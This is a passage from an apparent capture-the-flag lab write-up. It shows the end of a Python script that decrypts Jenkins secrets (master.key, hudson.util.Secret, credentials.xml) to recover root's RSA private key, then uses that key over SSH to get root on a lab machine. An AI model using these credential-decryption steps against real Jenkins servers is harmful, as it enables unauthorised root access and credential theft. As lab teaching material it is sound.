        else:
            decrypted_path = encrypted_credential.with_suffix(f'.decrypted{encrypted_credential.suffix}')
            with open(decrypted_path, 'w') as file:
                file.write(decrypted_content)
            print(decrypted_path)


if __name__ == '__main__':
    main()
```
{% endcode %}

Run the decryption script.

{% code overflow="wrap" %}
```bash
python3 decrypt.py master.key hudson.util.Secret credentials.xml
```
{% endcode %}

The script creates `credentials.decrypted.xml`, which contains root's RSA private key.

<figure><img src="../../.gitbook/assets/image (3349).png" alt=""><figcaption></figcaption></figure>

Save the key as `id_rsa`, set restrictive permissions, and connect as `root`.

{% code overflow="wrap" %}
```bash
nano id_rsa

chmod 600 id_rsa 

ssh root@10.129.230.220
```
{% endcode %}

This provides access to the root flag.

<figure><img src="../../.gitbook/assets/image (3350).png" alt=""><figcaption></figcaption></figure>
